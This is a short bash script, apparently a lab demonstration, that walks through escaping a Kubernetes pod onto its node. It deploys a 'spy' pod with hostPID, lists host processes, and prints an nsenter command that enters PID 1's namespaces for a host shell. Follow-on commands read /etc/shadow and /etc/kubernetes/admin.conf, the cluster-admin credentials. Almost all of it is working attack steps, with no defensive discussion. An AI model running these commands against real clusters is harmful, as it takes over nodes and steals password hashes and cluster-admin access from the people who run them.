#!/usr/bin/env bash
echo "=== HostPID + nsenter Node Escape ==="
echo ""
echo "--- Step 1: Deploy spy pod with hostPID ---"
kubectl apply -f spy-pod.yaml
kubectl wait --for=condition=Ready pod/spy --timeout=60s

echo ""
echo "--- Step 2: View ALL host processes from inside pod ---"
kubectl exec spy -- ps auxww | head -20

echo ""
echo "--- Step 3: Find kubelet process ---"
kubectl exec spy -- ps auxww | grep kubelet | head -1

echo ""
echo "--- Step 4: Escape to host via nsenter ---"
echo "Run interactively:"
echo "  kubectl exec -it spy -- nsenter -t 1 -m -u -i -n -p -- bash"
echo ""
echo "Once on the host:"
echo "  hostname        # shows NODE hostname, not pod"
echo "  cat /etc/shadow # host shadow file"
echo "  cat /etc/kubernetes/admin.conf  # cluster admin kubeconfig"

echo ""
echo "--- Cleanup ---"
echo "kubectl delete pod spy --force --grace-period=0"
